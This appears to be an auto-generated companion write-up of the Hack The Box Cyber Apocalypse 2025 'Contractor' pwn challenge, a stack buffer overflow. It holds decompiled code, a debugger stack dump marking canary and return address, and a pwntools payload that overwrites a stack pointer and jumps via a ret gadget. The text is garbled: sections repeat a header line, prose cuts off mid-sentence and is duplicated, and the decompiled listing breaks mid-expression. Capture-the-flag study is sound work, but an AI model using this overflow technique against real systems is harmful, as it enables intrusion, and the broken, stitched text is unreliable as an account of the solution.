# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5D56EF03746FAF80`
> Repository: hackthebox/cyber-apocalypse-2025
> Original path: pwn/[Medium] Contractor/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/pwn/[Medium]%20Contractor/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Cyber Apocalypse 2025
**Difficulty:** 

## Description

Contractor ​ 19th December 2024/ Document No. D24.102.XX ​ Prepared By: w3th4nds ​ Challenge Author(s): w3th4nds ​ Difficulty: Medium ​ Classification: Official

## Concept

Contractor ​ 19th December 2024/ Document No. D24.102.XX ​ Prepared By: w3th4nds ​ Challenge Author(s): w3th4nds ​ Difficulty: Medium ​ Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic C, Buffer Overflows, Stack internals.

## Tools

python, gdb, checksec

## Phases

### analysis: Disassembly

Starting with main(): The code is pretty big, but the overall is: It uses alloca to allocate memory on the stack 00001478 int64_t rax_2 = ((COMBINE(0, 0x13f) / 0x10) * 0x10); 00001478 00001492 while (i != (&var_28 - (rax_2 & 0xfffffffffffff000))) 00001492 { 00001494 i -= _init; 0000149b *(uint64_t*)((char*)i + 0xff8) = *(uint64_t*)((char*)i + 0xff8); 00001492 } 00001492 000014af void* rsp_1 = ((char*)i - ((uint64_t)(rax_2 & 0xfff))); 000014af 000014be if (((uint64_t)(rax_2 & 0xfff)) != 0) 000014

```c
00001441  int32_t main(int32_t argc, char** argv, char** envp)

00001441  {
00001445      int64_t __saved_rbp_1;
00001445      int64_t __saved_rbp = __saved_rbp_1;
00001449      int32_t var_28;
00001449      int32_t* i = &var_28;
0000144d      void* fsbase;
0000144d      int64_t canary = *(uint64_t*)((char*)fsbase + 0x28);
00001478      int64_t rax_2 = ((COMBINE(0, 0x13f) / 0x10) * 0x10);
00001478      
❓️00001492      while (i != (&var_28 - (rax_2 & 0xfffffffffffff000)))
00001492      {
00001494          i -= _init;
0000149b          *(uint64_t*)((char*)i + 0xff8) = *(uint64_t*)((char*)i + 0xff8);
❓️00001492      }
00001492      
000014af      void* rsp_1 = ((char*)i - ((uint64_t)(rax_2 & 0xfff)));
000014af      
000014be      if (((uint64_t)(rax_2 & 0xfff)) != 0)
000014be      {
000014c9          void* rax_5 = ((((uint64_t)(rax_2 & 0xfff)) - 8) + rsp_1);
000014cc          *(uint64_t*)rax_5 = *(uint64_t*)rax_5;
000014be      }
000014be      
000014db      uint64_t rax_9 = ((((char*)rsp_1 + 0xf) >> 4)  4)
00001772              {
000019be              label_19be:
000019be                  printf("\n%s[%sSir Alaric%s]: Are you mo…", "\x1b[1;31m", "\x1b[1;33m", "\x1b[1;31m");
000019c8                  exit(0x520);
000019c8                  /* no return */
00001772              }
00001772              
0000177b              if (rax_44 == 3)
0000177b              {
000018df                  printf("\n%s[%sSir Alaric%s]: Did you sa…", "\x1b[1;34m", "\x1b[1;33m", "\x1b[1;34m");
000018fd                  __isoc99_scanf(&data_23c6, (rax_9 + 0x110));
00001902                  counter += 1;
0000177b              }
0000177b              else
0000177b              {
00001784                  if (rax_44 > 3)
00001784                      goto label_19be;
00001784                  
0000178d                  if (rax_44 == 1)
0000178d                  {
000017be                      printf("\n%s[
```

### analysis: Debugging

It is important to note that the pointer inf (as we’ll refer to it), which points to the Info structure, is located at a higher memory address than the stack area allocated for Info. This placement makes it vulnerable to being overwritten during a buffer overflow. Similarly, local variables in the same stack frame are also susceptible to being overwritten. Although you cannot directly leak the stack address, the macro read function, which is not null-terminated, allows you to shift the pointer i

```bash
pwndbg> x/50gx 0x7fffffffdc10
0x7fffffffdc10:	0x0000000041414141	0x0000000000000000 // name
0x7fffffffdc20:	0x0000000042424242	0x0000000000000000 // reason
0x7fffffffdc30:	0x0000000000000000	0x0000000000000000
0x7fffffffdc40:	0x0000000000000000	0x0000000000000000
0x7fffffffdc50:	0x0000000000000000	0x0000000000000000
0x7fffffffdc60:	0x0000000000000000	0x0000000000000000
0x7fffffffdc70:	0x0000000000000000	0x0000000000000000
0x7fffffffdc80:	0x0000000000000000	0x0000000000000000
0x7fffffffdc90:	0x0000000000000000	0x0000000000000000
0x7fffffffdca0:	0x0000000000000000	0x0000000000000000
0x7fffffffdcb0:	0x0000000000000000	0x0000000000000000
0x7fffffffdcc0:	0x0000000000000000	0x0000000000000000
0x7fffffffdcd0:	0x0000000000000000	0x0000000000000000
0x7fffffffdce0:	0x0000000000000000	0x0000000000000000
0x7fffffffdcf0:	0x0000000000000000	0x0000000000000000
0x7fffffffdd00:	0x0000000000000000	0x0000000000000000
0x7fffffffdd10:	0x0000000000000000	0x0000000000000000
0x7fffffffdd20:	0x000000000000000b	0x0000000000004343 // age, specialty
0x7fffffffdd30:	0x0000000000000000	0x0000555555555b50 // leaked address
0x7fffffffdd40:	0x0000000000000000	0x00007fffffffdc10 // local variables
0x7fffffffdd50:	0x00007fffffffde50	0x69f4f0d93c406a00 // canary
0x7fffffffdd60:	0x0000000000000000	0x00007ffff7df9083 // ret address
0x7fffffffdd70:	0x0000000000000071	0x00007fffffffde58
0x7fffffffdd80:	0x00000001f7fbd7a0	0x0000555555555441
0x7fffffffdd90:	0x0000555555555b50	0x16790fe34929ead8
```

**Expected:** return address.

### analysis: Debugging (command 2)

It is important to note that the pointer inf (as we’ll refer to it), which points to the Info structure, is located at a higher memory address than the stack area allocated for Info. This placement makes it vulnerable to being overwritten during a buffer overflow. Similarly, local variables in the same stack frame are also susceptible to being overwritten. Although you cannot directly leak the stack address, the macro read function, which is not null-terminated, allows you to shift the pointer i

```python
# Step 3: Craft the payload and trigger the vulnerability
sla('> ', '4')
payload  = b'\x00' * 0x20
payload += b'\x3f'
payload += p64(e.address + 0x101a)  # ret gadget
payload += p64(e.sym.contract)
payload += b'A' * 0x20
sla(': ', payload)
```

**Expected:** return address.

## Source

- Repository: `hackthebox/cyber-apocalypse-2025`
- Path: `pwn/[Medium] Contractor/README.md`
- Commit: `843bdcc55112c5b68b05b5fe706fbbb1dad9b551`
- URL: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/pwn/[Medium]%20Contractor/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
